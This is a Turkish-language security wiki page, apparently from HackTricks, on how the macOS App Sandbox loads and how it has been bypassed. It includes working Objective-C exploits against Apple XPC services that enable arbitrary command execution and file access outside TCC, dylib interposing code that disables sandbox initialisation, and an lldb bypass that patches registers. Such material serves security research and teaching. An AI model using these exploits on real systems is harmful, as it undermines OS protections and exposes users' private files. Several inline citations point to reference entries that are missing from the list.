# <span class="translation-source-anchor" id="macos-sandbox-debug--bypass"></span>macOS Sandbox’ını Hata Ayıklama ve Atlatma

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sandbox-loading-process"></span>Sandbox yükleme süreci

<figure><img src="../../../../../images/image (901).png" alt=""><figcaption><p>Görsel: <a href="http://newosxbook.com/files/HITSB.pdf">http://newosxbook.com/files/HITSB.pdf</a></p></figcaption></figure>

Önceki görselde, **sandbox’ın nasıl yükleneceği** , **`com.apple.security.app-sandbox`** yetkisine sahip bir uygulama çalıştırıldığında gözlemlenebilir.

Derleyici, `/usr/lib/libSystem.B.dylib` dosyasını ikili dosyaya bağlar.

Ardından, **`libSystem.B`** , **`securityd`**’ye uygulamanın yetkilerini gönderen **`xpc_pipe_routine`** çağrılana kadar çeşitli işlevleri çağırır. Securityd, sürecin sandbox içinde karantinaya alınması gerekip gerekmediğini denetler ve gerekiyorsa süreci karantinaya alır.\
Son olarak, **`__sandbox_ms`** çağrısıyla sandbox etkinleştirilir; bu da **`__mac_syscall`**’ı çağırır.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="possible-bypasses"></span>Olası Atlatma Yöntemleri

### <span class="translation-source-anchor" id="bypassing-quarantine-attribute"></span>Karantina özniteliğini atlatma

Sandbox içinde çalışan süreçlerin oluşturduğu **dosyalara** , sandbox’tan kaçışları önlemek için **karantina özniteliği** eklenir: yeni bir uygulama bırakıp çalıştırmayı denerseniz, karantina işareti bunu engeller. Bu nedenle, **karantina özniteliği *olmadan* bir dosya veya klasör bırakabilirseniz App Sandbox’tan kaçabilirsiniz** — yalnızca bir `.app` paketi bırakıp `open` ile başlatın; çünkü yeni başlatılan süreç sandbox’ınız altında değil, LaunchServices altında çalışır.

**Karantinasız bir dosya bırakmanın** güvenilir yolu, **dosyayı sizin için oluşturmasını başka bir süreçten istemektir**. Mickey Jin’in [**macOS Sandbox Kaçışlarında Yeni Bir Dönem**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) başlıklı yazısında belgelendiği üzere, **App Sandbox** bırakılan dosyaları karantinaya alırken, **Service Sandbox altında çalışan XPC hizmetleri bunu yapmaz**. Bu nedenle, kimlik doğrulaması gerektirmeyen çeşitli XPC hizmetleri “karantina aklama” için bir araç olarak kullanılabilir:<sup>[[4]](#references)</sup>

- **CVE-2023-27944** (`TrialArchivingService`) ve **CVE-2023-32414** (`ArchiveService`): Sandbox içindeki bir uygulamanın ilettiği arşivi seçilen konuma çıkarır ve çıkarılan içeriğe **karantina xattr özniteliğini aktarmaz** .
- **CVE-2023-42977** (`PerfPowerServicesSignpostReader`): `submitSignpostDataWithConfig:` içindeki yol geçişi güvenlik açığı, **karantinasız olarak rastgele dizinler oluşturulmasına** olanak tanıdı; bu da kapsayıcının dışında eksiksiz bir `.app` paketi dizin yapısı oluşturmak için yeterlidir.
- **CVE-2024-27864** (`diskimagescontroller.xpc`): Karantinaya alınmış bir DMG’yi bağlar, ancak **oluşan aygıtı karantinaya almaz**; böylece bağlı birimdeki uygulamalar başlatılabilir.

> [!TIP]
> Çıkarma işlemi genellikle **çalıştırılabilir izin bitini kaldırır**. CVE-2023-27944’te kullanılan geçici çözüm, paketinin ana çalıştırılabilir dosyası olarak mevcut, imzalı bir sistem ikili dosyasına (ör. `/System/Library/CoreServices/Automator Application Stub`) işaret eden bir **sembolik bağlantı** yerleştirmekti. Böylece bırakılan dosyaya `+x` izni vermek gerekmeden başlatılabilir.

> [!CAUTION]
> Bunun işe yaramasının nedeni, denetimin **başlatılan öğenin işaretine** göre yapılmasıdır: *“Bir uygulama veya başka bir çalıştırılabilir kod Finder’dan ya da grafik kullanıcı arayüzünden çalıştırıldığında, macOS yüklemeden önce karantina işaretini denetler”*, ve ancak bundan sonra *“tam ‘ilk çalıştırma’ güvenlik denetimleri için Gatekeeper’a devredilir”* ([Karantina açıklaması](https://eclecticlight.co/2021/12/11/explainer-quarantine/)). Başlattığınız pakette işaret yoksa Gatekeeper denetimi de yok demektir — yukarıdaki CVE’lerin sağladığı imkân tam olarak budur.<sup>[[5]](#references)</sup>
>
> Bir `.app` paketi çalıştırılmak üzere zaten yetkilendirilmişse (üzerinde “çalıştırma yetkisi verildi” işaretli bir karantina xattr özniteliği varsa), onu da kötüye kullanabilirsiniz... ancak artık bazı ayrıcalıklı TCC izinlerine sahip olmadığınız sürece **`.app`** paketlerinin içine yazamazsınız (sandbox içindeyken bu izinlere sahip olmazsınız).

### <span class="translation-source-anchor" id="abusing-open-functionality"></span>Open işlevini kötüye kullanma

[**Word korumalı alanını aşmaya yönelik son örneklerde**](macos-office-sandbox-bypasses.md#word-sandbox-bypass-via-login-items-and-.zshenv), **`open`** CLI işlevinin korumalı alanı aşmak için nasıl kötüye kullanılabileceği görülebilir.


{{#ref}}
macos-office-sandbox-bypasses.md
{{#endref}}

### <span class="translation-source-anchor" id="launch-agentsdaemons"></span>Launch Agent'lar/Daemon'lar

Bir uygulamanın **korumalı alanda çalışması amaçlanmış** olsa bile (`com.apple.security.app-sandbox`), örneğin **bir LaunchAgent'tan çalıştırılırsa** (`~/Library/LaunchAgents`) korumalı alanı aşmak mümkündür.\
[**Bu yazıda**](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818) açıklandığı üzere, korumalı alanda çalışan bir uygulamayla kalıcılık sağlamak istiyorsanız, uygulamanın LaunchAgent olarak otomatik çalışmasını sağlayabilir ve belki DyLib ortam değişkenleri aracılığıyla kötü amaçlı kod enjekte edebilirsiniz.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-auto-start-locations"></span>Otomatik Başlatma Konumlarını Kötüye Kullanma

Korumalı alandaki bir işlem, **yazma** iznine sahip olduğu bir konuma **daha sonra korumalı alan dışında çalışan bir uygulamanın ikili dosyayı çalıştıracağı** şekilde erişebiliyorsa, ikili dosyayı oraya **yerleştirerek** korumalı alandan çıkabilir. Bu tür konumlara `~/Library/LaunchAgents` ve `/System/Library/LaunchDaemons` iyi örneklerdir.

Bunun için **2 adım** bile gerekebilir: Kodunuzu çalıştırıp onu **korumalı alan dışında çalıştırılacağı** bir konuma yazacak bir işlemi, **daha izin verici bir korumalı alanla** (`file-read*`, `file-write*`) çalıştırmak.

**Otomatik Başlatma konumları** hakkında bu sayfaya göz atın:


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

### <span class="translation-source-anchor" id="abusing-other-processes"></span>Diğer işlemleri kötüye kullanma

Korumalı alandaki bir işlemden, daha az kısıtlayıcı korumalı alanlarda (veya hiç korumalı alan olmadan) çalışan **diğer işlemleri ele geçirebilirseniz** , onların korumalı alanlarından çıkabilirsiniz:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="available-system-and-user-mach-services"></span>Kullanılabilir Sistem ve Kullanıcı Mach hizmetleri

Korumalı alan, `application.sb` profilinde tanımlanan XPC aracılığıyla belirli **Mach hizmetleriyle** iletişime izin verir. Bu hizmetlerden birini **kötüye kullanabilirseniz** , **korumalı alandan çıkabilirsiniz**.

[Bu incelemede](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) belirtildiği gibi, Mach hizmetleriyle ilgili bilgiler `/System/Library/xpc/launchd.plist` dosyasında saklanır. Dosyada `<string>System</string>` ve `<string>User</string>` aranarak tüm Sistem ve Kullanıcı Mach hizmetleri bulunabilir.<sup>[[4]](#references)</sup>

Ayrıca, `bootstrap_look_up` çağrısı yaparak bir Mach hizmetinin korumalı alandaki bir uygulama tarafından kullanılabilir olup olmadığını kontrol edebilirsiniz:

```objectivec
void checkService(const char *serviceName) {
    mach_port_t service_port = MACH_PORT_NULL;
    kern_return_t err = bootstrap_look_up(bootstrap_port, serviceName, &service_port);
    if (!err) {
      NSLog(@"available service:%s", serviceName);
      mach_port_deallocate(mach_task_self_, service_port);
    }
}

void print_available_xpc(void) {
    NSDictionary<NSString*, id>* dict = [NSDictionary dictionaryWithContentsOfFile:@"/System/Library/xpc/launchd.plist"];
    NSDictionary<NSString*, id>* launchDaemons = dict[@"LaunchDaemons"];
    for (NSString* key in launchDaemons) {
      NSDictionary<NSString*, id>* job = launchDaemons[key];
      NSDictionary<NSString*, id>* machServices = job[@"MachServices"];
      for (NSString* serviceName in machServices) {
          checkService(serviceName.UTF8String);
      }
    }
}
```

### <span class="translation-source-anchor" id="available-pid-mach-services"></span>Kullanılabilir PID Mach hizmetleri

Bu Mach hizmetleri ilk olarak [bu incelemede korumalı alandan çıkmak](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) için kötüye kullanıldı. O sırada, bir uygulamanın ve çerçevesinin ihtiyaç duyduğu **tüm XPC hizmetleri** uygulamanın PID etki alanında görünürdü (bunlar, `ServiceType` değeri `Application` olan Mach hizmetleridir).<sup>[[4]](#references)</sup>

**Bir PID etki alanı XPC hizmetiyle iletişim kurmak** için, onu uygulama içinde aşağıdaki gibi bir satırla kaydetmek yeterlidir:

```objectivec
[[NSBundle bundleWithPath:@“/System/Library/PrivateFrameworks/ShoveService.framework"]load];
```

Ayrıca, `System/Library/xpc/launchd.plist` içinde `<string>Application</string>` aranarak tüm **Application** Mach hizmetleri bulunabilir.

Geçerli XPC hizmetlerini bulmanın bir başka yolu da şuradakileri kontrol etmektir:

```bash
find /System/Library/Frameworks -name "*.xpc"
find /System/Library/PrivateFrameworks -name "*.xpc"
```

Bu tekniğin kötüye kullanıldığı çeşitli örnekler [**orijinal incelemede**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) bulunabilir; aşağıda ise özetlenmiş birkaç örnek verilmiştir.<sup>[[4]](#references)</sup>

#### /System/Library/PrivateFrameworks/StorageKit.framework/XPCServices/storagekitfsrunner.xpc

Bu hizmet, her XPC bağlantısına her zaman `YES` döndürerek izin verir ve `runTask:arguments:withReply:` yöntemi rastgele parametrelerle rastgele bir komut çalıştırır.

İstismar «şu kadar basitti»:

```objectivec
@protocol SKRemoteTaskRunnerProtocol
-(void)runTask:(NSURL *)task arguments:(NSArray *)args withReply:(void (^)(NSNumber *, NSError *))reply;
@end

void exploit_storagekitfsrunner(void) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/StorageKit.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.storagekitfsrunner"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(SKRemoteTaskRunnerProtocol)];
    [conn setInterruptionHandler:^{NSLog(@"connection interrupted!");}];
    [conn setInvalidationHandler:^{NSLog(@"connection invalidated!");}];
    [conn resume];
    
    [[conn remoteObjectProxy] runTask:[NSURL fileURLWithPath:@"/usr/bin/touch"] arguments:@[@"/tmp/sbx"] withReply:^(NSNumber *bSucc, NSError *error) {
        NSLog(@"run task result:%@, error:%@", bSucc, error);
    }];
}
```

#### /System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework/XPCServices/AudioAnalyticsHelperService.xpc

Bu XPC hizmeti, her zaman `YES` döndürerek tüm istemcilere izin veriyordu ve `createZipAtPath:hourThreshold:withReply:` yöntemi bir klasörün yolunu kabul edip onu ZIP dosyasına sıkıştırıyordu.

Bu nedenle sahte bir uygulama klasörü yapısı oluşturup sıkıştırmak, ardından karantinadan çıkarıp çalıştırarak korumalı alanın dışına çıkmak mümkündür; çünkü yeni dosyalarda karantina özniteliği bulunmaz.

İstismar şöyleydi:

```objectivec
@protocol AudioAnalyticsHelperServiceProtocol
-(void)pruneZips:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
-(void)createZipAtPath:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
@end
void exploit_AudioAnalyticsHelperService(void) {
    NSString *currentPath = NSTemporaryDirectory();
    chdir([currentPath UTF8String]);
    NSLog(@"======== preparing payload at the current path:%@", currentPath);
    system("mkdir -p compressed/poc.app/Contents/MacOS; touch 1.json");
    [@"#!/bin/bash\ntouch /tmp/sbx\n" writeToFile:@"compressed/poc.app/Contents/MacOS/poc" atomically:YES encoding:NSUTF8StringEncoding error:0];
    system("chmod +x compressed/poc.app/Contents/MacOS/poc");
    
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.internal.audioanalytics.helper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(AudioAnalyticsHelperServiceProtocol)];
    [conn resume];
    
    [[conn remoteObjectProxy] createZipAtPath:currentPath hourThreshold:0 withReply:^(id *error){
        NSDirectoryEnumerator *dirEnum = [[[NSFileManager alloc] init] enumeratorAtPath:currentPath];
        NSString *file;
        while ((file = [dirEnum nextObject])) {
            if ([[file pathExtension] isEqualToString: @"zip"]) {
                // open the zip
                NSString *cmd = [@"open " stringByAppendingString:file];
                system([cmd UTF8String]);

                sleep(3); // wait for decompression and then open the payload (poc.app)
                NSString *cmd2 = [NSString stringWithFormat:@"open /Users/%@/Downloads/%@/poc.app", NSUserName(), [file stringByDeletingPathExtension]];
                system([cmd2 UTF8String]);
                break;
            }
        }
    }];
}
```

#### /System/Library/PrivateFrameworks/WorkflowKit.framework/XPCServices/ShortcutsFileAccessHelper.xpc

Bu XPC hizmeti, herhangi bir bağlantıyı kabul eden `extendAccessToURL:completion:` yöntemi aracılığıyla XPC istemcisine rastgele bir URL için okuma ve yazma erişimi sağlar. XPC hizmetinin FDA erişimi olduğundan, bu izinleri kötüye kullanarak TCC'yi tamamen atlatmak mümkündür.

İstismar şöyleydi:

```objectivec
@protocol WFFileAccessHelperProtocol
- (void) extendAccessToURL:(NSURL *) url completion:(void (^) (FPSandboxingURLWrapper *, NSError *))arg2;
@end
typedef int (*PFN)(const char *);
void expoit_ShortcutsFileAccessHelper(NSString *target) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/WorkflowKit.framework"]load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.WorkflowKit.ShortcutsFileAccessHelper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(WFFileAccessHelperProtocol)];
    [conn.remoteObjectInterface setClasses:[NSSet setWithArray:@[[NSError class], objc_getClass("FPSandboxingURLWrapper")]] forSelector:@selector(extendAccessToURL:completion:) argumentIndex:0 ofReply:1];
    [conn resume];
    
    [[conn remoteObjectProxy] extendAccessToURL:[NSURL fileURLWithPath:target] completion:^(FPSandboxingURLWrapper *fpWrapper, NSError *error) {
        NSString *sbxToken = [[NSString alloc] initWithData:[fpWrapper scope] encoding:NSUTF8StringEncoding];
        NSURL *targetURL = [fpWrapper url];
        
        void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib", 2);
        PFN sandbox_extension_consume = (PFN)dlsym(h, "sandbox_extension_consume");
        if (sandbox_extension_consume([sbxToken UTF8String]) == -1)
            NSLog(@"Fail to consume the sandbox token:%@", sbxToken);
        else {
            NSLog(@"Got the file R&W permission with sandbox token:%@", sbxToken);
            NSLog(@"Read the target content:%@", [NSData dataWithContentsOfURL:targetURL]);
        }
    }];
}
```

### <span class="translation-source-anchor" id="static-compiling--dynamically-linking"></span>Statik Derleme ve Dinamik Bağlama

[**Bu araştırma**](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/), korumalı alanı atlatmanın 2 yolunu ortaya çıkardı. Korumalı alan, **libSystem** kitaplığı yüklendiğinde kullanıcı alanından uygulanır. Bir ikili dosya bu kitaplığın yüklenmesini önleyebilirse korumalı alana hiç alınmaz:<sup>[[2]](#references)</sup>

- İkili dosya **tamamen statik olarak derlenmişse**, bu kitaplığın yüklenmesini önleyebilirdi.
- **İkili dosyanın herhangi bir kitaplık yüklemesi gerekmiyorsa** (çünkü bağlayıcı da libSystem içindedir), libSystem'i yüklemesi gerekmez.

### <span class="translation-source-anchor" id="shellcodes"></span>Shellcode’lar

ARM64'te **kabuk kodlarının bile** `libSystem.dylib`'e bağlanması gerektiğini unutmayın:

```bash
ld -o shell shell.o -macosx_version_min 13.0
ld: dynamic executables or dylibs must link with libSystem.dylib for architecture arm64
```

### <span class="translation-source-anchor" id="not-inherited-restrictions"></span>Devralınmayan kısıtlamalar

**[Bu yazının bonus bölümünde](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)** açıklandığı gibi, şu tür bir korumalı alan kısıtlaması:<sup>[[4]](#references)</sup>

```
(version 1)
(allow default)
(deny file-write* (literal "/private/tmp/sbx"))
```

örneğin şu komutu çalıştıran yeni bir süreçle aşılabilir:

```bash
mkdir -p /tmp/poc.app/Contents/MacOS
echo '#!/bin/sh\n touch /tmp/sbx' > /tmp/poc.app/Contents/MacOS/poc
chmod +x /tmp/poc.app/Contents/MacOS/poc
open /tmp/poc.app
```

Ancak elbette bu yeni süreç, üst süreçteki yetkilendirme haklarını veya ayrıcalıkları devralmaz.

### <span class="translation-source-anchor" id="replacing-an-inherited-sandbox-with-spawn-attributes-older-macos"></span>Devralınan korumalı alanı süreç başlatma öznitelikleriyle değiştirme (eski macOS)

Normal bir `posix_spawn()` alt süreci, üst sürecinin korumalı alanını devralır. Şubat 2026 düzeltmesinden önceki macOS derlemelerinde, korumalı alandaki bir üst süreç bunun yerine `posix_spawnattr_setmacpolicyinfo_np()` aracılığıyla `Sandbox` MAC politikasına **yerleşik bir profil adı** iletebilirdi. Bunun ardından alt süreç, üst sürecin kısıtlamaları *yerine* bu profili alırdı. Yerleşik `no-network` profili kullanıcının ana dizinine erişime yine de izin veriyordu; bu nedenle `/bin/bash` gibi bir alt süreç, App Sandbox içindeki üst sürecin erişemediği dosyalar üzerinde işlem yapabiliyordu. Bu, süreci ayrı bir hizmetin başlattığı [LaunchServices `open` yolundan](#not-inherited-restrictions) farklıdır. Genel girdi yolunu görmek için [MACF politikasına özgü süreç başlatma öznitelikleri](../../macos-macf-mandatory-access-control-framework.md#policy-specific-spawn-attributes-as-a-macf-input) bölümüne bakın.<sup>[[7]](#references)</sup>

Sınırı **etkilenmiş, yalıtılmış bir macOS ana makinesinde** test etmek için uygulama kapsayıcısının dışında, ana dizinde zararsız bir kanarya dosyası oluşturun. Aynı alt süreci önce sıradan `posix_spawn()` ile, ardından `no-network` seçen bir Sandbox spawn öznitelik bloğuyla, zaten sandbox içinde olan bir üst süreçten çalıştırın; alt sürecin kanarya dosyasını okuyup okuyamadığını karşılaştırın. Aşağıdaki kod parçası, Siguza'nın [örnek başlatıcısındaki](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec) özel `sandbox_spawnattr_t` tanımını ve işlev bildirimlerini kullanır. Bunu bir test uygulamasına entegre ederken olağan hata işleme mekanizmalarını ekleyin.<sup>[[7]](#references)[[8]](#references)</sup>

```c
sandbox_spawnattr_t sb;
posix_spawnattr_t attr;
pid_t pid;
char *argv[] = {"/bin/bash", "-c", "cat \"$HOME/sandbox-canary.txt\"", NULL};
sandbox_spawnattrs_init(&sb);
sandbox_spawnattrs_setprofilename(&sb, "no-network");
posix_spawnattr_init(&attr);
posix_spawnattr_setmacpolicyinfo_np(&attr, "Sandbox", &sb, sizeof(sb));
int err = posix_spawn(&pid, "/bin/bash", NULL, &attr, argv, environ);
if (!err) waitpid(pid, NULL, 0);
```

`posix_spawn()` çağrısının başarılı dönmesi, sandbox'tan çıkıldığının kanıtı değildir: **alt sürecin etkin dosya erişimini** sıradan alt süreç temel çizgisiyle karşılaştırın. Yamalanmış sistemler, özel `com.apple.private.security.sandbox-spawnattrs` yetkisi yoksa, sandbox içindeki bir çağıranın istediği yerleşik profili reddeder. Bu tarihsel davranışı güncel bir atlatma yöntemi olarak değerlendirmeyin.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="entitlements"></span>Yetkiler

Bir uygulama belirli bir **yetkiye** sahipse, bazı **eylemlerin** **Sandbox tarafından izinli olabileceğini** unutmayın; örneğin:

```scheme
(when (entitlement "com.apple.security.network.client")
      (allow network-outbound (remote ip))
      (allow mach-lookup
             (global-name "com.apple.airportd")
             (global-name "com.apple.cfnetwork.AuthBrokerAgent")
             (global-name "com.apple.cfnetwork.cfnetworkagent")
             [...]
```

### <span class="translation-source-anchor" id="interposting-bypass"></span>Interposing ile atlatma

**Interposing** hakkında daha fazla bilgi için şunlara bakın:


{{#ref}}
../../../macos-proces-abuse/macos-function-hooking.md
{{#endref}}

#### <span class="translation-source-anchor" id="interpost-_libsecinit_initializer-to-prevent-the-sandbox"></span>Sandbox'ı önlemek için `_libsecinit_initializer` üzerinde interposing uygulayın

```c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>

void _libsecinit_initializer(void);

void overriden__libsecinit_initializer(void) {
    printf("_libsecinit_initializer called\n");
}

__attribute__((used, section("__DATA,__interpose"))) static struct {
	void (*overriden__libsecinit_initializer)(void);
	void (*_libsecinit_initializer)(void);
}
_libsecinit_initializer_interpose = {overriden__libsecinit_initializer, _libsecinit_initializer};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand
_libsecinit_initializer called
Sandbox Bypassed!
```

#### <span class="translation-source-anchor" id="interpost-__mac_syscall-to-prevent-the-sandbox"></span>Sandbox'ı önlemek için `__mac_syscall` üzerinde interposing uygulayın

```c:interpose.c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>
#include <string.h>

// Forward Declaration
int __mac_syscall(const char *_policyname, int _call, void *_arg);

// Replacement function
int my_mac_syscall(const char *_policyname, int _call, void *_arg) {
    printf("__mac_syscall invoked. Policy: %s, Call: %d\n", _policyname, _call);
    if (strcmp(_policyname, "Sandbox") == 0 && _call == 0) {
        printf("Bypassing Sandbox initiation.\n");
        return 0; // pretend we did the job without actually calling __mac_syscall
    }
    // Call the original function for other cases
    return __mac_syscall(_policyname, _call, _arg);
}

// Interpose Definition
struct interpose_sym {
    const void *replacement;
    const void *original;
};

// Interpose __mac_syscall with my_mac_syscall
__attribute__((used)) static const struct interpose_sym interposers[] __attribute__((section("__DATA, __interpose"))) = {
    { (const void *)my_mac_syscall, (const void *)__mac_syscall },
};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand

__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 0
Bypassing Sandbox initiation.
__mac_syscall invoked. Policy: Quarantine, Call: 87
__mac_syscall invoked. Policy: Sandbox, Call: 4
Sandbox Bypassed!
```

### <span class="translation-source-anchor" id="debug--bypass-sandbox-with-lldb"></span>lldb ile Sandbox'ta hata ayıklama ve Sandbox'ı atlatma

Sandbox içinde olması gereken bir uygulama derleyelim:

{{#tabs}}
{{#tab name="sand.c"}}

```c
#include <stdlib.h>
int main() {
    system("cat ~/Desktop/del.txt");
}
```

{{#endtab}}

{{#tab name="entitlements.xml"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
<key>com.apple.security.app-sandbox</key>
<true/>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="Info.plist"}}

```xml
<plist version="1.0">
<dict>
    <key>CFBundleIdentifier</key>
    <string>xyz.hacktricks.sandbox</string>
    <key>CFBundleName</key>
    <string>Sandbox</string>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

Ardından uygulamayı derleyin:

```bash
# Compile it
gcc -Xlinker -sectcreate -Xlinker __TEXT -Xlinker __info_plist -Xlinker Info.plist sand.c -o sand

# Create a certificate for "Code Signing"

# Apply the entitlements via signing
codesign -s <cert-name> --entitlements entitlements.xml sand
```

> [!CAUTION]
> Uygulama, **Sandbox'ın izin vermeyeceği** **`~/Desktop/del.txt`** dosyasını **okumaya** çalışacak.\
> Sandbox atlatıldıktan sonra dosya okunabileceğinden buraya bir dosya oluşturun:
>
> ```bash
> echo "Sandbox Bypassed" > ~/Desktop/del.txt
> ```

Sandbox'ın ne zaman yüklendiğini görmek için uygulamada hata ayıklayalım:

```bash
# Load app in debugging
lldb ./sand

# Set breakpoint in xpc_pipe_routine
(lldb) b xpc_pipe_routine

# run
(lldb) r

# This breakpoint is reached by different functionalities
# Check in the backtrace is it was de sandbox one the one that reached it
# We are looking for the one libsecinit from libSystem.B, like the following one:
(lldb) bt
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x00000001873d4178 libxpc.dylib`xpc_pipe_routine
    frame #1: 0x000000019300cf80 libsystem_secinit.dylib`_libsecinit_appsandbox + 584
    frame #2: 0x00000001874199c4 libsystem_trace.dylib`_os_activity_initiate_impl + 64
    frame #3: 0x000000019300cce4 libsystem_secinit.dylib`_libsecinit_initializer + 80
    frame #4: 0x0000000193023694 libSystem.B.dylib`libSystem_initializer + 272

# To avoid lldb cutting info
(lldb) settings set target.max-string-summary-length 10000

# The message is in the 2 arg of the xpc_pipe_routine function, get it with:
(lldb) p (char *) xpc_copy_description($x1)
(char *) $0 = 0x000000010100a400 "<dictionary: 0x6000026001e0> { count = 5, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REGISTRATION_MESSAGE_SHORT_NAME_KEY\" => <string: 0x600000c00d80> { length = 4, contents = \"sand\" }\n\t\"SECINITD_REGISTRATION_MESSAGE_IMAGE_PATHS_ARRAY_KEY\" => <array: 0x600000c00120> { count = 42, capacity = 64, contents =\n\t\t0: <string: 0x600000c000c0> { length = 14, contents = \"/tmp/lala/sand\" }\n\t\t1: <string: 0x600000c001e0> { length = 22, contents = \"/private/tmp/lala/sand\" }\n\t\t2: <string: 0x600000c000f0> { length = 26, contents = \"/usr/lib/libSystem.B.dylib\" }\n\t\t3: <string: 0x600000c00180> { length = 30, contents = \"/usr/lib/system/libcache.dylib\" }\n\t\t4: <string: 0x600000c00060> { length = 37, contents = \"/usr/lib/system/libcommonCrypto.dylib\" }\n\t\t5: <string: 0x600000c001b0> { length = 36, contents = \"/usr/lib/system/libcompiler_rt.dylib\" }\n\t\t6: <string: 0x600000c00330> { length = 33, contents = \"/usr/lib/system/libcopyfile.dylib\" }\n\t\t7: <string: 0x600000c00210> { length = 35, contents = \"/usr/lib/system/libcorecry"...

# The 3 arg is the address were the XPC response will be stored
(lldb) register read x2
  x2 = 0x000000016fdfd660

# Move until the end of the function
(lldb) finish

# Read the response
## Check the address of the sandbox container in SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY
(lldb) memory read -f p 0x000000016fdfd660 -c 1
0x16fdfd660: 0x0000600003d04000
(lldb) p (char *) xpc_copy_description(0x0000600003d04000)
(char *) $4 = 0x0000000100204280 "<dictionary: 0x600003d04000> { count = 7, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ID_KEY\" => <string: 0x600000c04d50> { length = 22, contents = \"xyz.hacktricks.sandbox\" }\n\t\"SECINITD_REPLY_MESSAGE_QTN_PROC_FLAGS_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY\" => <string: 0x600000c04e10> { length = 65, contents = \"/Users/carlospolop/Library/Containers/xyz.hacktricks.sandbox/Data\" }\n\t\"SECINITD_REPLY_MESSAGE_SANDBOX_PROFILE_DATA_KEY\" => <data: 0x600001704100>: { length = 19027 bytes, contents = 0x0000f000ba0100000000070000001e00350167034d03c203... }\n\t\"SECINITD_REPLY_MESSAGE_VERSION_NUMBER_KEY\" => <int64: 0xaa3e660cef06712f>: 1\n\t\"SECINITD_MESSAGE_TYPE_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_FAILURE_CODE\" => <uint64: 0xaabe660cef067127>: 0\n}"

# To bypass the sandbox we need to skip the call to __mac_syscall
# Lets put a breakpoint in __mac_syscall when x1 is 0 (this is the code to enable the sandbox)
(lldb) breakpoint set --name __mac_syscall --condition '($x1 == 0)'
(lldb) c

# The 1 arg is the name of the policy, in this case "Sandbox"
(lldb) memory read -f s $x0
0x19300eb22: "Sandbox"

#
# BYPASS
#

# Due to the previous bp, the process will be stopped in:
Process 2517 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000187659900 libsystem_kernel.dylib`__mac_syscall
libsystem_kernel.dylib`:
->  0x187659900 <+0>:  mov    x16, #0x17d
    0x187659904 <+4>:  svc    #0x80
    0x187659908 <+8>:  b.lo   0x187659928               ; <+40>
    0x18765990c <+12>: pacibsp

# To bypass jump to the b.lo address modifying some registers first
(lldb) breakpoint delete 1 # Remove bp
(lldb) register write $pc 0x187659928 #b.lo address
(lldb) register write $x0 0x00
(lldb) register write $x1 0x00
(lldb) register write $x16 0x17d
(lldb) c
Process 2517 resuming
Sandbox Bypassed!
Process 2517 exited with status = 0 (0x00000000)
```

> [!WARNING] > **Sandbox atlatılmış olsa bile TCC,** kullanıcıya sürecin masaüstündeki dosyaları okumasına izin verip vermediğini sorar

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Jonathan Levin - Apple Sandbox'ı: Girdaba Daha Derinlemesine Bakış (HITB GSEC 2016 slaytları)](http://newosxbook.com/files/HITSB.pdf)
- [2] [Saagar Jha - Mac App Store Sandbox'ından Kaçış](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/)
